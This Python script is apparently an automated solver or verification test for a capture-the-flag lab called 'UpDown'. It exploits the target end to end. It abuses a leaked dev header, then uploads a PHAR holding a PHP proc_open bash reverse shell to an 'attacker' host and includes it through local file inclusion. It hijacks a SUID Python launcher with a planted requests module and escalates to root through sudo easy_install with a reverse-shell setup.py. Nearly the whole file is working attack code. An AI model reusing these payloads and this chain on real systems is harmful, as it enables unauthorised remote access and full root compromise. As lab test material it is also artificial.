#!/usr/bin/env python3
import email.utils
import hashlib
import io
import os
import queue
import re
import socket
import socketserver
import subprocess
import tarfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests

TARGET = os.getenv("UPDOWN_TARGET", "http://updown-target")
WEB_FLAG = "TTP{updown_web_9d4b7c2a}"
USER_FLAG = "TTP{updown_user_4f8a2c6e}"
ROOT_FLAG = "TTP{updown_root_7b3e1d95}"
DEV_HEADERS = {"Special-Dev": "only4dev"}

class SlowHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        time.sleep(0.35)
        body = b"siteisup test endpoint\n"
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *_args):
        pass

class CallbackListener:
    def __init__(self, port):
        self.sock = socket.socket()
        self.sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.sock.bind(("0.0.0.0", port))
        self.sock.listen(4)
        self.sock.settimeout(0.5)
        self.connections = queue.Queue()
        self.thread = threading.Thread(target=self._accept, daemon=True)
        self.thread.start()

    def _accept(self):
        while True:
            try:
                conn, _ = self.sock.accept()
                conn.settimeout(0.5)
                self.connections.put(conn)
            except socket.timeout:
                continue
            except OSError:
                return

    def wait(self, timeout=25):
        conn = self.connections.get(timeout=timeout)
        conn.settimeout(0.5)
        return conn

    def close(self):
        try:
            self.sock.close()
        except OSError:
            pass

def read_until(sock, marker, timeout=12):
    deadline = time.time() + timeout
    data = b""
    while marker not in data and time.time() < deadline:
        try:
            chunk = sock.recv(65536)
            if not chunk:
                break
            data += chunk
        except socket.timeout:
            continue
    if marker not in data:
        raise AssertionError("shell command did not reach marker %r; output=%r" % (marker, data[-1200:]))
    return data.decode("utf-8", errors="replace")

def shell_command(sock, command, marker, timeout=12):
    sock.sendall((command + "\nprintf '%s\n' '" + marker + "'\n").encode())
    return read_until(sock, marker.encode(), timeout)

def b64(value):
    import base64
    return base64.b64encode(value.encode()).decode()

def php_phar(path, files):
    source = r'''
<?php
$archive = new Phar($argv[1]);
$archive->startBuffering();
foreach (array_slice($argv, 2) as $item) {
    list($name, $file) = explode("=", $item, 2);
    $archive->addFromString($name, file_get_contents($file));
}
$urls = str_repeat("http://attacker:8081/wait\n", 24);
$archive->setStub("<?php\n?>\n" . $urls . "<?php __HALT_COMPILER(); ?>");
$archive->stopBuffering();
'''
    php_file = "/tmp/updown-build-phar.php"
    with open(php_file, "w", encoding="utf-8") as handle:
        handle.write(source)
    command = ["php", "-d", "phar.readonly=0", php_file, path]
    for name, filename in files.items():
        command.append(name + "=" + filename)
    subprocess.run(command, check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)

def wait_upload_path(session, start_epoch, timeout=12):
    candidates = []
    for stamp in range(start_epoch - 3, start_epoch + 20):
        digest = hashlib.md5(str(stamp).encode()).hexdigest()
        candidates.append(digest)
    deadline = time.time() + timeout
    while time.time() < deadline:
        for digest in candidates:
            response = session.get(
                TARGET + "/dev/uploads/" + digest + "/",
                headers=DEV_HEADERS,
                timeout=2,
            )
            if response.status_code == 200 and "payload.phar" in response.text:
                return digest
        time.sleep(0.08)
    raise AssertionError("could not discover the time-derived upload directory while the upload loop was running")

def main():
    slow_server = ThreadingHTTPServer(("0.0.0.0", 8081), SlowHandler)
    threading.Thread(target=slow_server.serve_forever, daemon=True).start()

    listeners = [CallbackListener(port) for port in (4444, 4445, 4446)]
    session = requests.Session()

    # The public site must work directly by IP; no artificial VHost or hosts-file dependency.
    landing = session.get(TARGET + "/", timeout=10)
    assert landing.status_code == 200 and "Is my Website up?" in landing.text
    robots = session.get(TARGET + "/robots.txt", timeout=10)
    assert robots.status_code == 200 and "/releases/" in robots.text
    release_index = session.get(TARGET + "/releases/", timeout=10)
    assert release_index.status_code == 200 and "siteisup-source-2022-09-03.tar.gz" in release_index.text
    archive_response = session.get(TARGET + "/releases/siteisup-source-2022-09-03.tar.gz", timeout=15)
    assert archive_response.status_code == 200 and archive_response.content[:2] == b"\x1f\x8b"
    with tarfile.open(fileobj=io.BytesIO(archive_response.content), mode="r:gz") as archive:
        source = {name.rsplit("/", 1)[-1]: archive.extractfile(name).read().decode("utf-8", "replace")
                  for name in archive.getnames() if not name.endswith("/")}
    assert ".htaccess" in source and "Special-Dev" in source[".htaccess"]
    assert "include($_GET['page'] . \".php\")" in source["index.php"]
    assert "move_uploaded_file" in source["checker.php"] and "phar" not in source["checker.php"].lower()

    # Normal service flow and access-control boundary.
    normal = session.post(TARGET + "/", data={"site": "http://attacker:8081/normal", "debug": "1"}, timeout=10)
    assert normal.status_code == 200 and "is up" in normal.text.lower()
    assert session.get(TARGET + "/dev/").status_code == 403
    dev = session.get(TARGET + "/dev/?page=checker", headers=DEV_HEADERS, timeout=10)
    assert dev.status_code == 200 and "Batch website checker" in dev.text
    admin = session.get(TARGET + "/dev/?page=admin", headers=DEV_HEADERS, timeout=10)
    assert admin.status_code == 200 and "Admin panel" in admin.text

    # The PHAR contains both a phpinfo probe and the proc_open callback.
    info_php = "/tmp/updown-info.php"
    shell_php = "/tmp/updown-shell.php"
    with open(info_php, "w", encoding="utf-8") as handle:
        handle.write("<?php phpinfo(); ?>")
    with open(shell_php, "w", encoding="utf-8") as handle:
        handle.write(r'''<?php
$spec = array(
    0 => array("pipe", "r"),
    1 => array("pipe", "w"),
    2 => array("file", "/tmp/updown-proc-open.log", "a")
);
$command = "/bin/bash -c 'bash -i >& /dev/tcp/attacker/4444 0>&1'";
$process = proc_open($command, $spec, $pipes);
if (is_resource($process)) {
    fclose($pipes[0]);
    fclose($pipes[1]);
    proc_close($process);
}
?>''')
    phar_path = "/tmp/updown-payload.phar"
    php_phar(phar_path, {"info.php": info_php, "shell.php": shell_php})
    with open(phar_path, "rb") as handle:
        phar_bytes = handle.read()
    assert len(phar_bytes) < 10000
    # Confirm PHP can read the executable PHAR entry while the stub carries monitoring URLs.
    probe = subprocess.run(
        ["php", "-r", 'echo file_get_contents("phar://" . $argv[1] . "/info.php");', phar_path],
        check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True
    )
    assert "phpinfo" in probe.stdout.lower()

    # The executable PHAR stub contains trailing URL-check lines. The upload handler treats them as
    # ordinary monitoring inputs, keeping the archive present while a second request includes it.
    upload_started = int(time.time())
    upload_result = {}
    def submit_upload():
        try:
            upload_result["response"] = requests.post(
                TARGET + "/dev/?page=checker",
                headers=DEV_HEADERS,
                data={"check": "Check"},
                files={"file": ("payload.phar", phar_bytes, "application/octet-stream")},
                timeout=35,
            )
        except Exception as error:
            upload_result["error"] = repr(error)
    upload_thread = threading.Thread(target=submit_upload, daemon=True)
    upload_thread.start()
    upload_hash = wait_upload_path(session, upload_started)

    phpinfo = session.get(
        TARGET + "/dev/",
        params={"page": "phar://uploads/" + upload_hash + "/payload.phar/info"},
        headers=DEV_HEADERS,
        timeout=10,
    )
    if phpinfo.status_code != 200 or "PHP Version" not in phpinfo.text:
        print("PHAR_PHPINFO_STATUS=%s" % phpinfo.status_code)
        print("PHAR_PHPINFO_URL=%s" % phpinfo.url)
        print("PHAR_PHPINFO_BODY=%r" % phpinfo.text[:2400])
        raise AssertionError("PHAR inclusion did not return phpinfo")
    disabled_match = re.search(r'disable_functions.{0,1000}?<td class="v">(.*?)</td>', phpinfo.text, re.I | re.S)
    assert disabled_match, "phpinfo did not expose the disable_functions setting"
    assert "proc_open" not in disabled_match.group(1), disabled_match.group(1)

    include_result = {}
    def include_shell():
        try:
            include_result["response"] = requests.get(
                TARGET + "/dev/",
                params={"page": "phar://uploads/" + upload_hash + "/payload.phar/shell"},
                headers=DEV_HEADERS,
                timeout=30,
            )
        except Exception as error:
            include_result["error"] = repr(error)
    include_thread = threading.Thread(target=include_shell, daemon=True)
    include_thread.start()
    web_shell = listeners[0].wait()
    web_result = shell_command(
        web_shell,
        "id; cat /var/lib/siteisup/web.flag",
        "__UPDOWN_WEB_DONE__",
    )
    assert "www-data" in web_result and WEB_FLAG in web_result, web_result[-1200:]

    # www-data can execute the real SUID Python launcher; PYTHONPATH selects the attacker-controlled requests module.
    requests_module = r'''import os, socket
s = socket.socket()
s.connect(("attacker", 4445))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
os.execl("/bin/sh", "sh", "-i")
'''
    write_module = "echo '" + b64(requests_module) + "' | base64 -d > /tmp/requests.py"
    web_shell.sendall((write_module + "\nPYTHONPATH=/tmp /home/developer/dev/siteisup\n").encode())
    developer_shell = listeners[1].wait()
    user_result = shell_command(
        developer_shell,
        "id; cat /home/developer/user.txt; sudo -l",
        "__UPDOWN_USER_DONE__",
    )
    assert "developer" in user_result and USER_FLAG in user_result and "easy_install" in user_result, user_result[-1600:]

    # The real sudo-authorized easy_install executes setup.py with effective UID 0.
    setup_py = r'''import os, socket
s = socket.socket()
s.connect(("attacker", 4446))
for fd in (0, 1, 2):
    os.dup2(s.fileno(), fd)
os.execl("/bin/sh", "sh", "-i")
'''
    setup_command = (
        "mkdir -p /tmp/updown-root-package; "
        "echo '" + b64(setup_py) + "' | base64 -d > /tmp/updown-root-package/setup.py; "
        "sudo -n /usr/local/bin/easy_install /tmp/updown-root-package"
    )
    developer_shell.sendall((setup_command + "\n").encode())
    root_shell = listeners[2].wait()
    root_result = shell_command(root_shell, "id; cat /root/root.txt", "__UPDOWN_ROOT_DONE__")
    assert "uid=0(root)" in root_result and ROOT_FLAG in root_result, root_result[-1600:]

    print("PASS: public source-backup discovery -> PHP source/config analysis -> Special-Dev preview -> PHAR/LFI -> proc_open www-data -> SUID Python/PYTHONPATH developer -> sudo easy_install root")
    print("Flags verified through the external player's real network shells: Web, User, Root")

    for conn in (web_shell, developer_shell, root_shell):
        try:
            conn.close()
        except OSError:
            pass
    for listener in listeners:
        listener.close()
    slow_server.shutdown()
    upload_thread.join(timeout=25)
    include_thread.join(timeout=25)
    assert not upload_thread.is_alive(), "upload/checker request did not finish after the PHAR shell closed"
    assert not include_thread.is_alive(), "PHAR include request did not finish after the shell closed"
    assert "error" not in upload_result and upload_result["response"].status_code == 200, upload_result
    assert "error" not in include_result and include_result["response"].status_code == 200, include_result

if __name__ == "__main__":
    main()
